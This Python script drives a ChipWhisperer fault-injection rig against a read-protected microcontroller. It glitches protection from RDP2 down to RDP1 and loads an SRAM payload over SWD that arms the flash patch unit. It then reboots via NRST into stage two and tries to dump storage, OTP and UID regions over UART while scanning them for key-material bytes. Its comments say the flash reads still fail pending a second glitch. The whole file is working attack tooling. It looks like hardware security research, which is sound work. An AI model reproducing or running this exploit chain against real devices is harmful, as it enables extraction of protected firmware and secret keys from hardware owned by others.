#!/usr/bin/env python
"""fpb_jg_dump_nrst.py - NRST-reboot variant of the Joe Grand FPB flash-dump.

Supersedes the blip-ladder downgrade2 of fpb_jg_dump.py. Validated 2026-11-16:
a single NRST pulse (NO power cut) preserves the glitched RDP1 *and* SRAM, so the
payload advances stage1->stage2 with no re-glitch, no power blip, no core-hold.
(The blip ladder was wrong: a power blip POR-reverts RDP2, which disables SRAM-boot,
so stage1 could never re-run. See FINDINGS 2026-11-16 "NRST PIVOT WORKS".)

Flow:
  1. downgrade glitch -> RDP1 (SWD opens)       [glitch-1: VCAP crowbar, enable_only, lp]
  2. SWD: load payload_f2.bin to SRAM; verify
  3. SWD: SYSRESETREQ (BOOT0 high) -> stage1 runs from SRAM, arms FPB (RDP1 held)
  4. swd_release  (detach the DP so flash reads are permitted)
  5. NRST pulse (BOOT0 high, NO power cut) -> SRAM preserved + RDP1 persists
     -> payload advances stage1 -> stage2
  6. UART: 0x55 -> "stage 2!"; CMD_READCRC dump of storage/otp/uid.
     NOTE: flash reads currently FAULT at the RDP2 hardware access wall (SRAM reads
     fine, proving the protocol). Bypassing that needs glitch-2 (crowbar during the
     stage2 flash LDR) -- the next phase; this script is the scaffold it plugs into.

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
Run: /home/tdaly/.cwvenv/bin/python fpb_jg_dump_nrst.py
"""
import os, sys, time, struct
import chipwhisperer as cw
# reuse the proven helpers / config from the sibling module (single source of truth)
import fpb_jg_dump as F
from fpb_jg_dump import (PAYLOAD, SRAM, FP_CTRL, NRST, REGIONS,
                         land_rdp1, swd_open, swd_release, rdp_of, sysreset,
                         ser_open, read_data)

HERE = os.path.dirname(os.path.abspath(__file__))

def configure(scope):
    scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=F.REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io, NRST, 'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

def nrst_reboot(scope):
    """NRST pulse with BOOT0 high and NO power cut -> stage1->stage2 (SRAM + RDP1 held)."""
    scope.io.tio1=True; time.sleep(0.01)
    setattr(scope.io, NRST, 'gpio_low'); time.sleep(0.05)
    setattr(scope.io, NRST, 'high_z');  time.sleep(0.3)

def main():
    payload=open(PAYLOAD,'rb').read()
    print(f'[+] payload {len(payload)}B  regions: '+', '.join(f'{n}@{a:#x}' for n,a,_ in REGIONS), flush=True)
    scope=cw.scope(); configure(scope)

    # (1) downgrade -> RDP1
    print('[.] (1) downgrade glitch -> RDP1 ...', flush=True)
    land_rdp1(scope)
    # (2) payload -> SRAM + verify
    for i in range(0,len(payload),4):
        F._dev.set_mem32(SRAM+i, struct.unpack('<I', payload[i:i+4].ljust(4,b'\0'))[0])
    rb=b''.join(struct.pack('<I', F._dev.get_mem32(SRAM+i)) for i in range(0,len(payload),4))[:len(payload)]
    print(f'[+] (2) payload loaded @0x20000000  verify={"OK" if rb==payload else "MISMATCH"}', flush=True)
    if rb!=payload: print('[!] payload verify failed'); return
    # (3) SYSRESETREQ (BOOT0 high) -> stage1 arms FPB
    scope.io.tio1=True; time.sleep(0.01)
    sysreset(); swd_open(); time.sleep(0.1)
    fpc=F._dev.get_mem32(FP_CTRL); rdp=rdp_of()
    print(f'[+] (3) stage1 ran: FP_CTRL=0x{fpc:08x} (EN={fpc&1})  RDP=0x{rdp:02x}', flush=True)
    if not (fpc&1 and rdp==0xff):
        print('[!] FPB not armed / RDP lost - abort'); return
    # (4) release debugger, (5) NRST reboot -> stage2
    swd_release()
    print('[.] (5) NRST reboot (BOOT0 high, no power cut) -> stage2 ...', flush=True)
    nrst_reboot(scope)
    ser=ser_open(); greet=b''
    t0=time.time()
    while time.time()-t0 < 8:
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.08)
        greet=ser.read(64)
        if b'stage 2' in greet: break
    print(f'[+] stage2 greeting: {greet!r}', flush=True)
    if b'stage 2' not in greet:
        print('[!] stage2 did not greet - inspect'); return
    # (6) dump regions (flash FAULTS at RDP2 wall until glitch-2 is added; SRAM proves protocol)
    os.makedirs(os.path.join(HERE,'dumps'), exist_ok=True)
    for name,addr,length in REGIONS:
        try:
            data=read_data(ser,addr,length)
            if name=='uid':
                data=b''.join(reversed([data[i:i+4] for i in range(0,12,4)]))
            fp=os.path.join(HERE,'dumps',f'nrst_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
            nonff=sum(1 for b in data if b!=0xFF)
            mk=data.find(b'\x02\x00\x3c\x00')
            print(f'[+] {name} @0x{addr:08x} {length}B non-FF={nonff} -> {fp}'
                  + (f'  KEYMAT 02 00 3C 00 @+0x{mk:x}!' if mk>=0 else ''), flush=True)
        except Exception as e:
            print(f'[!] {name} @0x{addr:08x} failed: {e!r}  (EXPECTED at RDP2 until glitch-2)', flush=True)
    print('[.] done. (stage2 reached via NRST; flash dump pends glitch-2.)', flush=True)

if __name__=='__main__':
    main()
